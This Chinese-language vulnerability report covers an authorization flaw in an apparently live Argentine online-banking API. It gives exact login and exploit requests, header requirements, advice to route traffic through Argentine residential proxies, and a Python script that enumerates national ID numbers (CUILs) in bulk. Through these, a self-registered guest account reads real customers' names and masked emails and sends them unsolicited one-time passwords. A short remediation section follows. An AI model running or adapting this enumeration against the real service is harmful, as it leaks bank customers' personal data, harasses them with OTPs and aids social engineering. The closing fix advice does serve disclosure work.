# hb3 激活第一步 /activacion/cuil 越权：guest 按任意 CUIL 读出客户姓名+掩码邮箱并触发 OTP

## 一句话
`POST /api/usuarios/{usuarioId}/activacion/cuil` 只校验「请求带的是某个 guest 的有效 JWT」，
**不校验** body 里的 `cuil` 是否属于路径 `usuarioId`，也**不校验**该 guest 是否有权为他人发起激活。
用自己自建的 guest 账号（`usuarioId` 填自己的 id）+ 任意真实客户 CUIL，即可拿到
`200 {"cliente":true,"nombre":"<真实姓名>","email":"<掩码邮箱>","usuarioId":"<自己的 id>"}`，
同时服务端按该客户在银行预留的邮箱**真实投递 6 位激活 OTP**。

## 影响
1. **客户 PII 泄露**：姓名（全名）+ 掩码邮箱（首字符 + 末字符 + 域名，足以缩窄到唯一邮箱）。
2. **非授权 OTP 投递**：对任意客户的真实预留邮箱反复触发 6 位激活码，可骚扰 / 诱导社工 / 造成客户误操作，且服务端会记录为客户侧行为。
3. **枚举 oracle**：该端点同时回答「CUIL 是否存在本行客户」与「该客户是否已在 hb3 激活」，可离线拿 DNI 构造 CUIL 批量跑。
4. 不能直接接管账号：OTP 只到客户邮箱，攻击者收不到。

## 前置条件
1. hb3 API 公网可达（本例 `https://hb3.redlink.com.ar`）。
2. 出口为**阿根廷 IP**（AR 住宅代理）；本机挂代理时 `curl --noproxy '*'`、Python `requests.trust_env=False`。
3. 一个自建 `ROLE_GUEST` 账号（自助注册，`activo=false` 也能登录）。
4. 请求头齐全：`x-app-version`、`x-channel-id`、`x-fiid`、`x-device-fingerprint`、`x-request-id`、`x-tracking-id`。
5. 路径 `usuarioId` **必须等于 JWT 里的用户 id（sub）**，否则网关/服务返回 500。

## 步骤

### 0) 自建 guest 并登录拿 JWT
```http
POST /api/usuarios/autenticacion/login HTTP/1.1
Host: hb3.redlink.com.ar
Content-Type: application/json
x-app-version: 1.0.18
x-channel-id: HB3DE
x-fiid: 0903

{"nombreUsuario":"<自建用户名>","clave":"<REDACTED>","token":"","recaptchaAction":""}
```
→ `HTTP 200`，响应头 `Authorization: Bearer <JWT>`，JWT 中 `sub` 即自己的 `usuarioId`。

### 1) 核心请求：自己的 id + 任意他人 CUIL
```http
POST /api/usuarios/<MY_GUEST_ID>/activacion/cuil HTTP/1.1
Host: hb3.redlink.com.ar
Authorization: Bearer <guest JWT>
x-app-version: 1.0.18
x-channel-id: HB3DE
x-fiid: 0903
Content-Type: application/json

{"cuil":"<任意 11 位阿根廷 CUIL>"}
```

### 2) 三种回显
```json
HTTP 200
{"cliente":true,"nombre":"<真实客户姓名>","email":"<首字符>…<末字符>@<域名>","usuarioId":"<MY_GUEST_ID>"}
```
```json
HTTP 200
{"cliente":false}          // CUIL 不是本行客户
```
```json
HTTP 4xx
{"code":"USR_ACT013"}      // 该客户已在 hb3 激活；此路径不投 OTP
```

### 3) 归属校验缺失的证据
- 换任意真实客户 CUIL，仍然 `200`，且回显的 `usuarioId` **恒等于路径值（自己的 guest id）**，
  说明服务端根本没做「body.cuil → 该 usuarioId 所属客户」的绑定。
- 用同一个 guest JWT 连续打 N 个与账号毫无关系的 CUIL，全部 `200` 并返回不同真实姓名/掩码邮箱。
- 掩码邮箱与该客户在行内登记的邮箱逐位吻合（首字符、末字符、local-part 长度、域名），
  证明不是随机/假数据，而是真实客户主档回显。
- 对照组：对已激活客户的 CUIL 走到 `USR_ACT013`（非 200），说明响应在业务分支上真实分叉，
  排除「统一拦截 / 软 404 / 全量假 200」。

### 4) 批量枚举
```python
import requests, time
s = requests.Session(); s.trust_env = False
H = {"Authorization": f"Bearer {jwt}", "x-app-version": "1.0.18",
     "x-channel-id": "HB3DE", "x-fiid": "0903", "Content-Type": "application/json"}
for cuil in cuils:                      # 阿根廷规则 {20|23|27} + 8 位 DNI + 校验位
    r = s.post(f"https://hb3.redlink.com.ar/api/usuarios/{my_id}/activacion/cuil",
               headers=H, json={"cuil": cuil}, timeout=20, verify=False)
    print(cuil, r.status_code, r.text[:200])
    time.sleep(1.0)                      # 限速，避免风控与对客户过度投码
```

## 判据
| 响应 | 含义 |
|---|---|
| `200 {"cliente":true,"nombre":...,"email":...}` | CUIL 是真实客户且未激活；PII 泄露 + OTP 已发往客户邮箱 |
| `200 {"cliente":false}` | 该 CUIL 非本行客户 |
| 非 200 `USR_ACT013` | 客户已在 hb3 激活；不投码 |
| `500` | 路径 usuarioId ≠ JWT sub（用法错误，不是漏洞不存在） |
| `401` | 缺 device 头 / JWT 过期 |

## 失败常见原因
- 非 AR 出口 → 风控直接 4xx，先用 AR 住宅复测。
- 缺 `x-fiid` / `x-channel-id` / `x-app-version` → 401。
- 把别人的 id 填进路径 → 500；**越权点在 body 的 CUIL，不在路径**（路径只决定「谁的激活流程」）。
- 看到 `USR_ACT013` 就以为被修了：那是已激活客户的正常业务分支。
- 反复对同一客户请求 OTP 可能触发银行侧频控或产生客户告警，测试时控制次数并优先用自控样本。

## 关联
- 同族：`/api/usuarios/{id}/activacion/rp/token`（改密 OTP 只校验 JWT 不校验归属 → 可锁死他人 24h）。
- 同族：`/api/hb3-sfa/externo/usuario/configuracion`（按 credencialId 读他人 SFA 配置）。
- 未认证侧：`/api/usuarios/autenticacion/cliente` 也是 CUIL oracle，但需过 Enterprise reCAPTCHA；本条只需一个自注册 guest，成本更低。

## 修复建议
1. `activacion/cuil` 必须校验 `JWT.subject == path.usuarioId`，且 `body.cuil` 与该 usuarioId 存在服务端绑定关系；客户端指定 CUIL 一律拒绝。
2. 非本人/未发起激活流程 → 403，且不返回 `nombre` / `email`。
3. CUIL 查询加严格限速 + 人机校验；OTP 投递前要求与 CUIL 归属一致的前置校验与频控。
4. 全 API 统一由网关注入「主体-资源」归属校验，避免逐接口漏配。